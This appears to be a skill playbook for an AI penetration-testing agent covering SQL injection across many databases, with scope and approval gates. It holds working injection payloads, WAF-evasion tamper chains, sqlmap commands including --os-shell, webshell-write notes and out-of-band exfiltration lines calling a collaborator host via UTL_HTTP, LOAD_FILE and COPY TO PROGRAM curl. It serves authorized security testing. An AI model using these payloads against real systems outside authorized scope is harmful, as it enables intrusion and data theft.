---
id: sql-injection
name: SQL Injection
description: "Error, boolean, time, UNION, stacked, second-order and OOB SQL injection across MySQL, MSSQL, Oracle, PostgreSQL, SQLite, DB2, BigQuery and Cassandra."
aliases: [sqli, sql, sql-injection]
triggers: [sql, sqli, sql injection, database, blind, union, boolean blind, time blind, error based, out of band, oob, second order, stacked queries, waf bypass, sqli waf]
route: sqli
---

# SQL Injection

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any sqlmap/nuclei/ffuf run > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- No destructive proofs: no UPDATE/DELETE widening, no xp_cmdshell enable without explicit approval. -->

## When to use

Any input that reaches a SQL query: URL query, POST body, JSON field, XML value,
HTTP header (`X-Forwarded-For`, `User-Agent`, `Referer`, `Cookie`), multipart
filename, JSON key name, URI path segment, GraphQL argument, or an `ORDER BY` /
`LIMIT` / `sort` parameter.

Also use when:

- A login, search, filter, or report endpoint behaves differently with `'` vs `''`.
- A 500 appears on `'` and disappears on `''`.
- An endpoint is backed by an ORM but builds a dynamic fragment.
- A second-order flow stores input and reuses it in another query.

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A stable baseline request/response for the exact parameter (raw, timestamped).
- One account you own (two if cross-user proof is needed later).
- OOB: user-provided Collaborator/Interactsh domain recorded in
  `notes/session-bootstrap.md`. Never curl/browse it yourself.
- Stop condition written: first record of sensitive data (or first confirmed
  server-side effect), then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to `sqlmap`, `nuclei`, `ffuf`, `gobuster`, `feroxbuster`, `arjun`, `kiterunner`, custom scripts.

## Phase 0 — Baseline and entry-point inventory

- [ ] Capture raw baseline for every candidate parameter (status, length, body, headers, timing).
- [ ] Test `'`, `''`, `"`, `;--`, `OR 1=1` — record which changes behavior.
- [ ] Check all parameter locations: query, body (JSON/XML/form/multipart), headers, cookies, path, key names.
- [ ] Map the request to the likely SQL verb: GET→SELECT, POST→INSERT, PUT/PATCH→UPDATE, DELETE→DELETE.
- [ ] Note response shape: in-band, error, blind (boolean), blind (time), or fully suppressed.

## Phase 1 — First-pass payload family (small, stable set)

```sql
'
' or 1=1--
' or '1'='1'--
1 or 1=1
') or ('1'='1
'; WAITFOR DELAY '0:0:5'--
' AND SLEEP(5)--
'||(SELECT pg_sleep(5))--
1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)
' order by 1--
' union select null--
```

Each payload is one variant. Log every result; do not chain blindly.

## Phase 2 — DBMS fingerprinting

| Clue | Likely DBMS | Next probe |
| --- | --- | --- |
| `You have an error in your SQL syntax` | MySQL | `SLEEP()`, `@@version` |
| `Microsoft OLE DB Provider` | MSSQL | `WAITFOR DELAY` |
| `PG::` / `PostgreSQL` | PostgreSQL | `pg_sleep()` |
| `ORA-` prefix | Oracle | `UTL_HTTP`/`UTL_INADDR` OOB |
| SQLite errors, local app | SQLite | `sqlite_master`, `pragma_table_info` |
| `backtick` + `project.dataset` | BigQuery | `INFORMATION_SCHEMA` |
| CQL-only errors | Cassandra | `ALLOW FILTERING` |

Version probes (in-band only, single row):

```sql
-- MySQL
SELECT VERSION(), @@datadir, @@global.secure_file_priv;
-- MSSQL
SELECT @@VERSION, DB_NAME(), USER_NAME();
-- Oracle
SELECT banner FROM v$version WHERE ROWNUM=1;
SELECT user FROM dual;
-- PostgreSQL
SELECT version(), current_database(), current_user;
-- SQLite
SELECT sqlite_version();
-- DB2
SELECT versionnumber, version_timestamp FROM sysibm.sysversions;
```

## Phase 3 — In-band extraction

### UNION (fast, low noise)

- [ ] Column count: `ORDER BY N--` until error; or `UNION SELECT NULL,NULL,...--`
- [ ] Find string column: replace `NULL` with `'a'` one at a time
- [ ] Concat by DBMS: `CONCAT(a,':',b)` (MySQL), `a+'|'+b` (MSSQL), `a||'|'||b` (Oracle/PG)
- [ ] Oracle requires `FROM dual` on the injected SELECT
- [ ] Extract metadata, then target table, then target row (stop at first record)

### Error-based

- [ ] `updatexml` / `extractvalue` (MySQL)
- [ ] `CAST(... AS INT)` (MSSQL, PostgreSQL) — `TrackingId='||CAST((SELECT username FROM users LIMIT 1) AS INT)--`
- [ ] `utl_inaddr.get_host_name` (Oracle) — `' AND 1=utl_inaddr.get_host_name((SELECT user FROM dual))--`
- [ ] ThinkPHP5 array key: `updatexml(1,concat(0x7e,(SELECT user()),0x7e),1)`

## Phase 4 — Blind inference (bounded, logged)

### Boolean

```sql
' AND SUBSTRING(username,1,1)='a'--
' AND ASCII(SUBSTRING(username,1,1))>96--
' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)=20)='a'--
```

Binary search over `ASCII()`; one character at a time; log position + char.

### Time-based

```sql
-- MSSQL (most reliable)
'; IF (SUBSTRING(username,1,1)='a') WAITFOR DELAY '0:0:5'--
-- MySQL
' AND IF(SUBSTRING(username,1,1)='a',SLEEP(5),0)--
-- PostgreSQL
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
-- Oracle (no SLEEP): DBMS_PIPE.RECEIVE_MESSAGE('a',5)
-- SQLite (no SLEEP): LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))
```

Caveats:

- Network jitter can fake a delay. Use 5–10s and repeat twice before believing.
- Avoid high-volume blind extraction; bound by password length and stop at first full record.

### Second-order

- [ ] Identify flows that store input and reuse it later (password change, profile update, admin action).
- [ ] Example: register `admin'--`, trigger password change — `UPDATE users SET password='new' WHERE username='admin'--'`.
- [ ] SQLMap: `--second-url="https://target/profile"` + `--second-req=second_request.txt`.

## Phase 5 — INSERT / UPDATE / DELETE (proof-only, non-destructive)

- [ ] INSERT: `test',(SELECT password FROM users LIMIT 1))-- -` (data lands in a visible column) — only on a row you own.
- [ ] UPDATE: `attacker@evil.com', is_admin='1` — non-destructive proof only; do not widen WHERE to other users.
- [ ] DELETE: time-based proof only — `1' AND IF((SELECT 1),SLEEP(5),0)--`. Never use `' OR '1'='1` (widens to every row = destructive).
- [ ] SQLMap for non-SELECT: `--technique=BST --risk=2 --level=2` (raise to 3 only with scope approval).

## Phase 6 — Out-of-band (OOB)

<!-- Only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->

- [ ] MSSQL: `xp_dirtree '\\<collab>\\share'`, `OPENROWSET('SQLOLEDB','...SERVER=<collab>,80;...',...)`
- [ ] Oracle: `UTL_HTTP.REQUEST('http://<collab>/'||(SELECT user FROM dual))`, `UTL_INADDR.GET_HOST_NAME(...)`, `UTL_SMTP`, `UTL_TCP`, `DBMS_LDAP.INIT(...)`
- [ ] MySQL (Windows): `LOAD_FILE(CONCAT('\\\\',(SELECT user()),'.<collab>\\share'))`
- [ ] PostgreSQL: `COPY (SELECT ...) TO PROGRAM 'curl http://<collab>/...'` (only with explicit approval)
- [ ] Correlate: source IP, UA, timestamp, unique marker. Stop at reachability; do not read credentials.
- [ ] DNS label limit 63 chars; chunk large values.

## Phase 7 — Filter / WAF evasion (one variable at a time)

- [ ] Comments: `SEL/**/ECT`, `UN/**/ION`
- [ ] Case: `UnIoN SeLeCt`
- [ ] URL encode: `%55NION`, `%53ELECT`
- [ ] Whitespace: `%09`, `%0a`, `%0b`, `SELECT(username)FROM(users)`
- [ ] No comma: `UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c`
- [ ] No quote: `CHAR(117,115,...)`, `0x7573...`, `$$admin$$` (PostgreSQL)
- [ ] No `=`: `LIKE`, `REGEXP`, `IN`, `BETWEEN`
- [ ] No SELECT: MySQL `handler`, `PREPARE` + hex, `mysql.innodb_table_stats`
- [ ] Double-write: `uunionnion sselectelect ffromrom`
- [ ] Polyglot: `SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/`
- [ ] Unicode: U+02BC `ʼ` → `'`, U+FF07 `＇` → `'`, `%%2727` → `'`
- [ ] SQLMap tamper chains (bounded, one chain at a time):
  - MySQL + ModSecurity CRS: `space2comment,between,randomcase,modsecurityversioned`
  - MySQL + Cloudflare: `space2comment,charencode,randomcase,between`
  - MSSQL + IIS: `space2mssqlblank,randomcase,charencode,sp_password`
  - Oracle enterprise WAF: `between,randomcase,charencode`
  - Double-proxy: `chardoubleencode,space2comment,randomcase`

## Phase 8 — SQLMap (bounded)

- [ ] Baseline: `sqlmap -u "$URL" -p id --level=2 --risk=1 --batch`
- [ ] Technique selection: `--technique=UE` (in-band, fast), `--technique=BT` (stealth), `--technique=BEUST` (thorough — scope approval).
- [ ] Custom marker: `--data="id=1*"`
- [ ] JSON: `--data='{"id":"1*"}' --content-type="application/json"`
- [ ] Cookie: `--cookie="id=1*" --level=2 --risk=2`
- [ ] Second-order: `--second-url` + `--second-req`
- [ ] WAF identify: `--identify-waf`
- [ ] Proxy: `--proxy=http://127.0.0.1:8080`
- [ ] Threads: `--threads=4` (default); 8 only if scope explicitly allows.
- [ ] `--os-shell` / `--os-pwn` / `xp_cmdshell` enable: requires explicit user approval + scope confirmation + non-production target; otherwise treat as out of scope.
- [ ] Record every invocation in `notes/tested-variants.md`.

## Phase 9 — GraphQL + SQLi

- [ ] Batched queries: each entry may hit a different resolver.
- [ ] Nested field args: `filter`, `where`, `search`, `orderBy`, `sort`, `limit`, `offset`.
- [ ] Mutation injection maps to INSERT/UPDATE.
- [ ] Introspection to enumerate args: `__schema { types { fields { name args { name } } } }`
- [ ] SQLMap: `--data='{"query":"{ user(id: \"1*\") { name } }"}' --content-type=application/json --technique=BEUST --tamper=space2comment`

## Phase 10 — DB-specific advanced notes

- **PostgreSQL**: `$$...$$`, `$tag$...$tag$`, `COPY FROM/TO`, `lo_import`/`lo_get`, PL/pgSQL only with approval.
- **MSSQL**: linked servers `OPENQUERY`, `EXEC (...) AT [srv]`, `xp_dirtree`/`xp_subdirs` for NTLM capture (OOB only, Collaborator domain), CLR assembly / Agent jobs only with approval.
- **Oracle**: `DBMS_PIPE.RECEIVE_MESSAGE`, `DBMS_LOCK.SLEEP`, `DBMS_SCHEDULER`, `DBMS_JAVA.RUNJAVA`, XMLTYPE XXE — approval required.
- **MySQL**: `HANDLER`, `PREPARE`+hex, `mysql.innodb_table_stats`, `sys.schema_table_statistics`, `DUMPFILE`.
- **SQLite**: `ATTACH DATABASE` webshell/crontab write, `load_extension` (rarely enabled), `writefile`, `RANDOMBLOB` heavy query.
- **DB2**: `sysibm.sysversions`, `syscat.schemata`, `QSYS2.QCMDEXC` (IBM i only), `chr()` concat.
- **BigQuery**: backticks, `INFORMATION_SCHEMA`, no SLEEP, no stacked queries.
- **Cassandra**: no JOIN/UNION/subquery/OR/SLEEP; `ALLOW FILTERING`, `/* */` only.

## High-value signals

- Boolean or time differential in a stable parameter.
- Visible error text with DBMS clues.
- UNION returns a column with reflected data.
- Second-order: stored input reappears in a new query context.
- OOB callback with the injected marker (source IP matches the target).
- A WAF bypass that reaches the app and produces a real server-side effect.
- API version drift: `/v1/` injectable while `/v3/` is parameterized.

## Evidence

- Raw baseline + modified request/response, UTC timestamps.
- Exact payload, encoding, and WAF tamper chain.
- For blind: the boolean/time oracle, positions, and full record (redacted).
- For OOB: Collaborator log excerpt (marker, timestamp, source IP).
- For second-order: both requests (storage and trigger).
- One-sentence impact statement, boundary crossed, and stop point.
- Redact cookies, tokens, PII, customer data; keep raw locally.

## False positives

- A `'` that breaks the page but is reflected, not executed (no DB error, no differential).
- SPA fallback that returns the same shell for every input.
- Cache artifacts (CDN serves a previously cached response for the `'` variant).
- WAF block page that looks like an error but never reaches the DB.
- Timing jitter that disappears on the second run.
- ORM parameterization where only the identifier is dynamic (confirm before claiming).
- SQLMap "vulnerable" output that does not reproduce with a manual payload.

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `boolean_differential`, `time_delay`, `union_reflection`,
  `error_text_leak`, `second_order_trigger`, `oob_callback`, `waf_bypass_reach`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` (Ten-question FP gate) before any report.
- Stop at the first sensitive record; do not enumerate further.
- No destructive proofs (UPDATE/DELETE widening, xp_cmdshell enable, file writes) without explicit approval.
- No high-volume blind extraction; bound by password/record length and stop.

## Reporting

Describe the parameter, the injection class (in-band/blind/OOB/second-order), the
DBMS, the WAF tamper chain (if any), and the data class reached. Include the raw
pair, the exact payload, and the stop point. Do not enumerate beyond the minimum
needed to prove impact.
